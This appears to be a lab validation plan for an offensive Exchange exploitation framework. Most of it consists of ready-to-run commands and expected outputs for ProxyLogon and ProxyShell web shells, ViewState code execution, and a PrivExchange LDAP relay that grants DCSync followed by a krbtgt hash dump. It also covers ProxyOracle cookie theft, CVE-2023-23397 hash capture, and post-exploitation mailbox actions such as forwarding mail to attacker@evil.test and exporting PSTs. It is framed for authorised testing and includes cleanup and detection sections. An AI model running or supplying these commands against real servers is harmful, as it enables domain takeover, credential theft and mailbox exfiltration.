# Lab validation plan

The framework is protocol-complete and covered by unit and mock integration
tests. Live behaviour must be confirmed against real Exchange builds; this
checklist is the plan used during engagements. Record results per workspace
and feed findings back into the modules.

Record every run in a workspace (`-o results/<name>`) and keep `report.html`
plus `loot/cleanup.json` as evidence.

## 1. Lab topology

| Host | Role | Notes |
| --- | --- | --- |
| `DC01` | AD DS, DNS | LDAP signing configurable for the relay test |
| `EXCH01` | Exchange Server | one snapshot per vulnerable build below |
| `ATTACKER` | Linux, this framework | must reach 443/25/8000 from Exchange |

Recommended base: Windows Server 2019 + Exchange 2019, one DC, one mailbox
user per role group. Take a VM snapshot before each test.

Builds to prepare (snapshot each):

| Build | Use |
| --- | --- |
| 2019 CU8 `15.2.792.3` | ProxyLogon, ViewState |
| 2019 CU9 RTM `15.2.858.5` | ProxyShell, ProxyOracle, ProxyNotShell/OWASSRF |
| 2019 CU11 `15.2.986.5` | ProxyNotShell (Nov 2022 patch absent) |
| 2019 CU13 `15.2.1258.x` | CVE-2024-21410 (EPA not enforced) |
| 2016 CU15 `15.1.1913.5` | PrivExchange (pre-Feb-2019 `PrepareAD`) |

Accounts: `alice` (plain mailbox), `svc_org` (Organization Management),
`svc_recipient` (Recipient Management), `svc_helpdesk` (Help Desk),
`svc_discovery` (Discovery Management).

## 2. Baseline

```bash
exdumper -t https://exch01.corp.local --no-verify -o results/baseline scan
exdumper -t https://exch01.corp.local --no-verify -u 'CORP\alice' -p '...' validate
exdumper -t https://exch01.corp.local --no-verify -u 'CORP\alice' -p '...' gal --limit 50
```

Pass criteria: build/product correct, EWS/OWA/ECP/MAPI/PowerShell detected,
`validate` reports the expected protocols, GAL returns directory entries.

## 3. ProxyLogon — CVE-2021-26855 / 27065

Target: 2019 CU8.

```bash
exdumper -t https://exch01.corp.local --no-verify -o results/proxylogon \
  exploit proxylogon --email alice@corp.local -vv
```

Expected:
- `Backend server discovered via RPC proxy: exch01...`
- `SID recovered: S-1-5-21-...`
- `ECP session established via proxyLogon.ecp (HTTP 241)`
- `Web shell verified at https://.../owa/auth/<rand>.aspx`

Then:

```bash
exdumper -t https://exch01.corp.local --no-verify shell info
exdumper -t https://exch01.corp.local --no-verify shell exec "whoami /all"
```

Expected shell identity: `nt authority\system` (or the app-pool identity if
hardened).

Cleanup:

```bash
exdumper -t https://exch01.corp.local --no-verify cleanup -w results/proxylogon/<workspace>
```

Pass criteria: `oab_restored: true`, `shell_removed: true`, the OAB
`ExternalUrl` is back to its original value in EAC.

## 4. ProxyShell — CVE-2021-34473 / 34523 / 31207

Target: 2019 CU9 RTM.

```bash
exdumper -t https://exch01.corp.local --no-verify -o results/proxyshell \
  exploit proxyshell --email alice@corp.local -vv
```

Expected: SID recovery, `PowerShell backend reachable (HTTP 200)`, role
assignment, draft staging, export request, `Web shell verified`.

Cleanup (removes export request, role assignment, draft and shell):

```bash
exdumper -t https://exch01.corp.local --no-verify cleanup -w results/proxyshell/<workspace>
```

Verify in EMS: `Get-MailboxExportRequest`, `Get-ManagementRoleAssignment -Role "Mailbox Import Export"`.

## 5. ViewState — CVE-2020-0688

Target: 2019 CU8, account with any mailbox (no admin).

```bash
exdumper -t https://exch01.corp.local --no-verify -u 'CORP\alice' -p '...' \
  -o results/viewstate exploit viewstate
```

Expected: `Code execution confirmed: https://.../<marker>.txt`.
Check `C:\inetpub\wwwroot\<marker>.txt` ownership: `NT AUTHORITY\SYSTEM`.

Cleanup: `cleanup -w results/viewstate/<workspace>` deletes the marker.

## 6. PrivExchange + LDAP relay → DCSync

Preconditions (lab): LDAP signing not required on `DC01`; Exchange
`PrepareAD` predates February 2019 so `Exchange Windows Permissions` still has
`WriteDACL` on the domain NC head.

```bash
# grant the attacker account DCSync by relaying the Exchange machine account
exdumper -t https://exch01.corp.local --no-verify -u 'CORP\alice' -p '...' \
  relay --to ldap://dc01.corp.local --coerce \
        --action grant-dcsync --grant-user attacker
```

Expected: `NTLM relay listener on 0.0.0.0:8000`, `push subscription created`,
`LDAP bind as CN=EXCH01,CN=Computers,...`, `granted DCSync to attacker (...)`.

Then from ATTACKER:

```bash
secretsdump.py -just-dc-user krbtgt CORP/attacker@dc01.corp.local
```

Revoke afterwards (requires another coercion):

```bash
exdumper -t https://exch01.corp.local --no-verify -u 'CORP\alice' -p '...' \
  relay --to ldap://dc01.corp.local --coerce --action revoke-dcsync --grant-user attacker
```

Pass criteria: `secretsdump` returns the `krbtgt` hash; revoke removes both
replication ACEs (check with `dacledit.py` or `Get-Acl`).

## 7. CVE-2024-21410 — relay to Exchange HTTP

Target: 2019 CU13 with EPA not enforced (`Get-ExchangeServer` / IIS
`applicationHost.config` shows `<extendedProtection tokenChecking="None">`).

```bash
exdumper -t https://exch01.corp.local --no-verify -u 'CORP\alice' -p '...' \
  relay --to https://exch01.corp.local/ews/exchange.asmx --coerce --action whoami
```

Expected: `relay succeeded` with a mailbox display name from the follow-up
EWS request. If the follow-up is challenged again, the target does not cache
connection auth — record it as a partial success (handshake relayed).

## 8. ProxyNotShell / OWASSRF — CVE-2022-41040/41080/41082

Target: 2019 CU11, EEMS not deployed.

```bash
exdumper -t https://exch01.corp.local --no-verify -u 'CORP\alice' -p '...' \
  -o results/owassrf exploit owassrf --email alice@corp.local
```

Then the ProxyNotShell variant (may be blocked by the mitigation regex):

```bash
exdumper -t https://exch01.corp.local --no-verify -u 'CORP\alice' -p '...' \
  -o results/proxynotshell exploit proxynotshell --email alice@corp.local
```

Expected: `Code execution confirmed via the XamlReader gadget`.

## 9. ProxyOracle — CVE-2021-31195 / 31196

Target: 2019 CU9 (May 2021 SU absent), Outlook Web App with FBA.

1. Deliver the XSS payload to a logged-in browser session:
   `exploit proxyoracle --xss-url` is generated by
   `ProxyOracleExploit.xss_url(target, "<attacker-ip>")`.
2. Capture cookies on an HTTP listener and feed them back:

```bash
exdumper -t https://exch01.corp.local --no-verify exploit proxyoracle \
  --cadata '<cadata>' --cadata-key '<key>' --cadata-iv '<iv>' \
  --cadata-sig '<sig>' --cadata-ttl '<ttl>' --workers 8
```

Expected: `Recovered credentials for CORP\alice`; the plaintext must match the
lab password. Typical cost: a few thousand requests.

## 10. CVE-2023-23397

Target: Windows 10/11 with unpatched Outlook, WebDAV redirector enabled.

```bash
# attacker listener (HTTP, port 80) — or use Responder on 445
exdumper -t https://exch01.corp.local --no-verify -u 'CORP\alice' -p '...' \
  exploit cve-2023-23397 --to victim@corp.local --unc '\\<attacker>@80\share\alert.wav'
```

Expected: victim's Outlook connects to the listener; capture shows
`CORP\victim` NetNTLMv2. Validate with `hashcat -m 5600` against the known
password.

## 11. Post-exploitation matrix

For each account, run against a real mailbox:

```bash
exdumper -t https://exch01.corp.local --no-verify -u 'CORP\svc_org' -p '...' --mailbox alice@corp.local mailbox dump --limit 50
exdumper ... mailbox search --query 'subject:invoice'
exdumper ... mailbox folders
exdumper ... mailbox rules --action create --name '.' --subject-word invoice --forward-to attacker@evil.test
exdumper ... mailbox rules --action list
exdumper ... mailbox delegates --action list
exdumper ... mailbox oof --action get
exdumper ... mailbox export --file-path '\\fileserver\share\alice.pst'
exdumper ... mailbox devices
exdumper ... ps Get-Mailbox -ResultSize 5
```

Pass criteria per role:
- Org Mgmt: everything succeeds.
- Recipient Mgmt: `Set-Mailbox`/delegates succeed; export fails without the
  self-assigned `Mailbox Import Export` role.
- Help Desk: mailbox option edits only; record the exact failures.
- Discovery: `Search-Mailbox` works; `New-MailboxExportRequest` fails.

## 12. Detection validation

With Sysmon + Windows auditing on the DC/Exchange:

| Test | Expected telemetry |
| --- | --- |
| ProxyLogon | 4688 `UMWorkerProcess.exe`/`w3wp.exe` → `cmd.exe`; `.aspx` under `FrontEnd\HttpProxy\owa\auth`; ECP `SetObject` in IIS logs; HTTP 241 |
| ProxyShell | `X-Rps-CAT` in PowerShell URL; `New-ManagementRoleAssignment` + `New-MailboxExportRequest` in admin audit; MRS events |
| ViewState | oversized `__VIEWSTATE` on `/ecp/default.aspx`; `w3wp.exe` → `cmd.exe` |
| PrivExchange | LDAP 4662 (`WriteDACL`) + 5136 (`nTSecurityDescriptor`); 4624 type 3 from EXCH01 to DC |
| 23397 | Outlook → attacker SMB/WebDAV egress; calendar item with `0x851F` |
| Post-ex | mailbox audit `MailboxLogin`, `UpdateInboxRules`; EWS `GetItem` volume |

Record whether each action was visible; add gaps to the roadmap.

## 13. Engagement validation

Before relying on a module against a customer:

1. Confirm the build and the applicable CVE in `scan`.
2. Run the module with `-vv` and keep the workspace as evidence.
3. Verify the primitive (shell, captured hash, decrypted credential) and that
   `cleanup` removes every artifact.
4. Record the role matrix results for the account used.
5. Capture the defender-side telemetry from section 12 and note gaps.

Findings (a chain that does not reproduce, a differing build, a detection
artefact) are fed back into the module and this plan.
